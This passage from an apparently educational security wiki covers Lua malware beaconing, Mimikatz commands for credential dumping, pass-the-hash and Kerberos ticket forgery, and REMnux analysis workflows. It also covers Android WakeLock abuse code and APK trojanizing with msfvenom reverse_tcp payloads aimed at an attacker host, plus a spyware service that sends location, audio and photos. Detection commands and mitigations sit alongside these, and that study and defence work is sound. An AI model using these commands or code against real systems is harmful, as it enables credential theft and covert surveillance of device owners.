        local commands = json.decode(response)
        execute_commands(commands)
    end
end

-- Beacon every 5 minutes
while true do
    beacon_home()
    socket.sleep(300)  -- 300 seconds = 5 minutes
end
```

### **🔍 Detecting Malicious Lua:**

### **🔍 Detecting Malicious Lua:**

**Static Analysis Indicators:**
- **Obfuscated Strings:** Excessive use of string.char(), table.concat()
- **Dynamic Loading:** load(), loadstring(), dofile() with encrypted data
- **System Calls:** FFI (Foreign Function Interface) usage for Windows/Linux APIs
- **Network Libraries:** socket, http, ssl modules for C2 communication
- **File Operations:** Unusual file access patterns, hidden file creation

**Dynamic Analysis Approach:**
```bash
# Monitor Lua process execution
strace -f -e trace=network,file lua malicious_script.lua

# Network traffic analysis
tcpdump -i eth0 -w lua_traffic.pcap host suspicious-domain.com

# File system monitoring
inotifywait -m -r /tmp /var/tmp --format '%T %w %f %e' --timefmt '%Y-%m-%d %H:%M:%S'
```

**Behavioral Indicators:**
- **Persistence:** Creating scheduled tasks, registry entries, startup scripts
- **Data Exfiltration:** Large outbound network transfers
- **Privilege Escalation:** Attempts to access system-level resources
- **Anti-Analysis:** VM detection, debugger evasion, time-based delays

**Forensic Lua Analysis Tools:**
- **Luadec:** Lua bytecode decompiler
- **IDA Pro:** Disassembler with Lua plugin support
- **Ghidra:** NSA reverse engineering framework
- **Custom Scripts:** Python/PowerShell for Lua artifact analysis

---

## 🔧 Advanced Attack Tools

### **🔑 Mimikatz**

**What is Mimikatz?**
Mimikatz is a post-exploitation tool that extracts plaintext passwords, hashes, PIN codes, and Kerberos tickets from memory. Created by Benjamin Delpy, it demonstrates serious Windows authentication weaknesses.

**Primary Capabilities:**

**1. Password Extraction:**
```cmd
# Basic password dumping
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Extract specific authentication data
sekurlsa::wdigest     # Windows Digest passwords
sekurlsa::kerberos    # Kerberos tickets
sekurlsa::msv         # NTLM hashes
sekurlsa::tspkg       # TsPkg passwords
```

**2. Pass-the-Hash Attacks:**
```cmd
# Use NTLM hash without cracking password
sekurlsa::pth /user:Administrator /domain:COMPANY /ntlm:aad3b435b51404eeaad3b435b51404ee /run:cmd.exe
```

**3. Golden Ticket Attacks:**
```cmd
# Create forged Kerberos tickets
kerberos::golden /user:FakeAdmin /domain:company.com /sid:S-1-5-21-1234567890-123456789-123456789 /krbtgt:aad3b435b51404eeaad3b435b51404ee /ticket:golden.kirbi
```

**4. Silver Ticket Attacks:**
```cmd
# Target specific services
kerberos::golden /user:FakeUser /domain:company.com /sid:S-1-5-21-1234567890-123456789-123456789 /target:server01.company.com /service:cifs /rc4:hash /ticket:silver.kirbi
```

**Mimikatz Usage Scenarios:**

**Legitimate Security Testing:**
- **Penetration Testing:** Assess Windows credential security
- **Red Team Exercises:** Simulate advanced persistent threats
- **Security Audits:** Identify credential exposure vulnerabilities
- **Incident Response Training:** Understand attacker techniques

**Malicious Usage:**
- **Lateral Movement:** Access other systems with stolen credentials
- **Persistence:** Maintain access through forged tickets
- **Privilege Escalation:** Obtain higher-level account access
- **Data Exfiltration:** Access sensitive resources with admin credentials

**Detection and Mitigation:**

**Detection Methods:**
```powershell
# PowerShell detection script
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4672} | 
    Where-Object {$_.Message -match "SeTcbPrivilege|SeDebugPrivilege"}

# Process monitoring
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4688} | 
    Where-Object {$_.Properties[5].Value -match "mimikatz|mimilib"}
```

**Mitigation Strategies:**
- **Credential Guard:** Windows Defender Credential Guard
- **LSA Protection:** Enable LSA (Local Security Authority) protection
- **Privilege Management:** Limit admin account usage
- **Network Segmentation:** Reduce lateral movement opportunities

### **🛠️ REMnux - The Ultimate Malware Analysis Toolkit**

**What is REMnux?**
REMnux is a Linux distribution specifically designed for reverse engineering and malware analysis. Created and maintained by Lenny Zeltser, it provides a comprehensive toolkit for security researchers.

**Key Features:**

**1. Pre-installed Analysis Tools:**
- **Static Analysis:** Ghidra, Radare2, objdump, strings, file
- **Dynamic Analysis:** Volatility, YARA, Wireshark, tcpdump
- **Network Analysis:** Burp Suite, mitmproxy, Netcat, Nmap
- **Document Analysis:** oledump, pdf-parser, peepdf, oletools

**2. Malware Sandboxing:**
- **Cuckoo Sandbox:** Automated malware analysis
- **CAPE Sandbox:** Configuration and payload extraction
- **Hybrid Analysis Integration:** Cloud-based analysis

**3. Memory Forensics:**
- **Volatility Framework:** RAM dump analysis
- **Rekall:** Advanced memory analysis
- **LiME:** Linux Memory Extractor

**REMnux Installation and Usage:**

**Installation Options:**
```bash
# Download REMnux VM (recommended)
wget https://remnux.org/get-remnux

# Install on existing Ubuntu
wget -O - https://remnux.org/get-remnux | sudo bash

# Docker container
docker pull remnux/remnux-distro:focal
```

**Common Analysis Workflows:**

**PDF Malware Analysis:**
```bash
# Analyze suspicious PDF
pdf-parser suspicious_document.pdf
peepdf suspicious_document.pdf
pdfid suspicious_document.pdf

# Extract embedded objects
pdf-parser -o 5 suspicious_document.pdf > extracted_object.bin
file extracted_object.bin
```

**Office Document Analysis:**
```bash
# Analyze malicious Word document
oledump.py malicious_document.docx
oleobj malicious_document.docx
oleid malicious_document.docx

# Extract VBA macros
olevba malicious_document.docx
```

**Network Traffic Analysis:**
```bash
# Analyze malware network communication
wireshark malware_traffic.pcap
tcpdump -r malware_traffic.pcap -nn
tshark -r malware_traffic.pcap -Y "dns or http"
```

**Memory Dump Analysis:**
```bash
# Volatility memory analysis
volatility -f memory_dump.raw imageinfo
volatility -f memory_dump.raw --profile=Win7SP1x64 pslist
volatility -f memory_dump.raw --profile=Win7SP1x64 netscan
volatility -f memory_dump.raw --profile=Win7SP1x64 malfind
```

**REMnux Specialized Tools:**

**JavaScript Deobfuscation:**
```bash
# SpiderMonkey JavaScript engine
js malicious_script.js

# Rhino JavaScript engine
rhino malicious_script.js

# Box-js (behavioral analysis)
box-js malicious_script.js
```

**Binary Analysis:**
```bash
# Ghidra project creation
analyzeHeadless /tmp/ghidra_project ProjectName -import malware.exe -scriptPath /opt/ghidra/scripts -postScript analyze_binary.py

# Radare2 analysis
r2 -A malware.exe
# Inside r2: aaa (analyze all), pdf (print disassembly function)
```

---

## 📱 Mobile Security Concepts

### **🔋 WakeLock Abuse**

**What is WakeLock?**
WakeLock is an Android power management feature that allows applications to keep the device CPU, screen, or other components active even when the user is not actively using the device.

**Legitimate WakeLock Uses:**
- **Media Players:** Keep playing music when screen is off
- **Navigation Apps:** Maintain GPS and display during driving
- **Alarm Clocks:** Ensure alarms function when device sleeps
- **Video Calls:** Prevent screen timeout during calls

**Types of WakeLocks:**

**1. CPU WakeLock (PARTIAL_WAKE_LOCK):**
```java
PowerManager powerManager = (PowerManager) getSystemService(Context.POWER_SERVICE);
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "MyApp::MyWakeLockTag");
wakeLock.acquire();
// Keep CPU running
wakeLock.release();
```

**2. Screen WakeLock (SCREEN_DIM_WAKE_LOCK, SCREEN_BRIGHT_WAKE_LOCK):**
```java
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.SCREEN_BRIGHT_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP,
    "MyApp::ScreenWakeLock");
wakeLock.acquire();
// Keep screen on and bright
wakeLock.release();
```

### **🦠 Malicious WakeLock Abuse:**

**Attack Scenarios:**

**1. Battery Drain Attack:**
```java
// Malicious code that drains battery
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "Malware::BackgroundMining");
wakeLock.acquire();
// Never release - keeps CPU active for cryptocurrency mining
// No wakeLock.release() call = permanent battery drain
```

**2. Persistent Background Activity:**
```java
// Maintain network connections for C2 communication
PowerManager.WakeLock wakeLock = powerManager.newWakeLock(
    PowerManager.PARTIAL_WAKE_LOCK, "SystemService::NetworkKeepAlive");
wakeLock.acquire();

while (true) {
    // Continuous communication with command & control server
    sendDataToC2Server();
    receiveCommandsFromC2();
    Thread.sleep(5000); // 5-second intervals
}
// Battery continuously drains for malicious communication
```

**3. Screen Overlay Attacks:**
```java
// Keep screen active for overlay attacks
PowerManager.WakeLock screenWakeLock = powerManager.newWakeLock(
    PowerManager.SCREEN_BRIGHT_WAKE_LOCK | PowerManager.ACQUIRE_CAUSES_WAKEUP,
    "SystemUI::OverlayService");
screenWakeLock.acquire();

// Display fake system dialogs over legitimate apps
showFakeSecurityDialog();
captureUserCredentials();
```

### **🔍 Detecting WakeLock Abuse:**

**Android Forensic Analysis:**

**1. Battery Usage Statistics:**
```bash
# ADB commands for battery analysis
adb shell dumpsys batterystats | grep -A 10 "Wake lock usage"
adb shell dumpsys batterystats | grep -A 5 "Top wake locks"

# Identify apps with excessive wake lock usage
adb shell dumpsys power | grep -A 20 "Wake Locks"
```

**2. Application Permission Analysis:**
```xml
<!-- AndroidManifest.xml - Check for wake lock permissions -->
<uses-permission android:name="android.permission.WAKE_LOCK" />
<uses-permission android:name="android.permission.DEVICE_POWER" />

<!-- Suspicious permission combinations -->
<uses-permission android:name="android.permission.INTERNET" />
<uses-permission android:name="android.permission.WAKE_LOCK" />
<uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />
```

**3. Runtime WakeLock Monitoring:**
```bash
# Monitor active wake locks
adb shell dumpsys power | grep -A 30 "PARTIAL_WAKE_LOCK"

# Battery historian analysis
python historian.py battery_dump.txt > battery_analysis.html
```

**Forensic Indicators of Abuse:**
- **Excessive Battery Drain:** Unusual power consumption patterns
- **Background Network Activity:** Continuous data usage when app not active
- **Thermal Issues:** Device heating due to constant CPU usage
- **Performance Degradation:** Slow device response due to resource exhaustion

### **📦 APK Manipulation**

**What is APK Manipulation?**
The process of modifying Android Application Package (APK) files to inject malicious code, bypass security measures, or alter application behavior.

**Common Manipulation Techniques:**

**1. Using Msfvenom (Metasploit Framework):**
```bash
# Generate malicious Android payload
msfvenom -p android/meterpreter/reverse_tcp LHOST=attacker_ip LPORT=4444 -o malicious_payload.apk

# Generate payload as raw binary for injection
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f raw -o payload.bin

# Embed payload in existing APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -x legitimate_app.apk -o trojanized_app.apk
```

**2. Manual APK Modification Process:**
```bash
# Decompile APK using apktool
apktool d original_app.apk -o decompiled_app/

# Navigate to decompiled directory
cd decompiled_app/

# Modify AndroidManifest.xml to add malicious permissions
vim AndroidManifest.xml
# Add: <uses-permission android:name="android.permission.RECORD_AUDIO" />
#      <uses-permission android:name="android.permission.CAMERA" />

# Inject malicious code into existing activity
# Add malicious service to smali code
cp malicious_service.smali smali/com/original/app/

# Recompile modified APK
cd ..
apktool b decompiled_app/ -o modified_app.apk
```

**3. APK Signing with Jarsigner:**
```bash
# Generate keystore for signing
keytool -genkey -v -keystore my-release-key.keystore -alias alias_name -keyalg RSA -keysize 2048 -validity 10000

# Sign APK with jarsigner
jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore my-release-key.keystore modified_app.apk alias_name

# Verify APK signature
jarsigner -verify -verbose -certs modified_app.apk

# Align APK for optimization (optional)
zipalign -v 4 modified_app.apk aligned_modified_app.apk
```

**Advanced APK Manipulation:**

**Code Injection Example:**
```java
// Original legitimate activity
public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        
        // Injected malicious code
        startService(new Intent(this, MaliciousService.class));
    }
}

// Malicious service (added to APK)
public class MaliciousService extends Service {
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Background malicious activities
        new Thread(() -> {
            while (true) {
                sendLocationData();
                recordAudio();
                capturePhotos();
                try { Thread.sleep(60000); } catch (InterruptedException e) {}
            }
        }).start();
        
        return START_STICKY; // Restart if killed
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
```

### **🔍 APK Forensic Analysis:**

**Static Analysis Tools:**
```bash
# JADX - Java decompiler
jadx-gui suspicious_app.apk

# APK Analyzer (Android Studio)
# File > Profile or Debug APK > Select APK

# VirusTotal API analysis
curl -X POST 'https://www.virustotal.com/vtapi/v2/file/scan' \
     -F 'key=YOUR_API_KEY' \
     -F 'file=@suspicious_app.apk'
```

**Dynamic Analysis:**
```bash
# Install APK on emulator/device
adb install suspicious_app.apk

# Monitor system calls
adb shell strace -p $(adb shell pidof com.suspicious.app)

# Network traffic monitoring
adb shell tcpdump -i any -w /sdcard/traffic.pcap
adb pull /sdcard/traffic.pcap

# File system monitoring
adb shell inotifywait -m -r /sdcard /data/data/com.suspicious.app
```

**Indicators of Malicious Modification:**
- **Excessive Permissions:** Requesting unnecessary dangerous permissions
- **Code Obfuscation:** Heavily obfuscated or encrypted code sections
- **Network Communication:** Unexpected connections to external servers
- **File System Access:** Unusual file read/write patterns
- **Signature Mismatch:** Different signature than original developer

---

## 📚 Additional Resources

### **🔗 Essential Cybersecurity Resources:**

**MITRE ATT&CK Framework**
- **URL:** https://attack.mitre.org/
- **Purpose:** Comprehensive knowledge base of adversary tactics and techniques
- **Use Cases:** Threat modeling, detection development, incident response
- **Features:** Technique descriptions, mitigation strategies, detection methods

**NIST Cybersecurity Framework**
- **URL:** https://www.nist.gov/cyberframework
- **Purpose:** Risk-based approach to cybersecurity management
- **Framework Functions:** Identify, Protect, Detect, Respond, Recover
- **Applications:** Organizational cybersecurity program development

**SANS Digital Forensics & Incident Response (DFIR)**
- **URL:** https://www.sans.org/cyber-aces/
- **Purpose:** Training and certification in digital forensics
- **Courses:** FOR508, FOR610, FOR572, FOR585
- **Resources:** Cheat sheets, tools, methodologies

**CISA (Cybersecurity and Infrastructure Security Agency)**
- **URL:** https://www.cisa.gov/
- **Purpose:** National cybersecurity guidance and alerts
- **Resources:** Vulnerability advisories, best practices, incident reporting
- **Tools:** Known Exploited Vulnerabilities Catalog

**Hacking Articles**
- **URL:** https://www.hackingarticles.in/
- **Content:** Comprehensive penetration testing tutorials
- **Topics:** Web application security, privilege escalation, forensics
- **Value:** Step-by-step attack demonstrations and defensive techniques

**REMnux Malware Analysis Distribution**
- **URL:** https://remnux.org/
- **Purpose:** Specialized Linux distribution for malware analysis
- **Tools:** 100+ pre-installed analysis tools
- **Documentation:** Extensive guides and tutorials



---

**⚠️ Legal Disclaimer:** 
This wiki is intended for **educational purposes only**. All tools, techniques, and examples should only be used on systems you own or have explicit written permission to test. Unauthorized use of these techniques may violate local, state, and federal laws. Always follow responsible disclosure practices and obtain proper authorization before conducting any security testing.

**📜 License:** This content is provided under the MIT License for educational and research purposes.

**🔄 Last Updated:** August 2025

---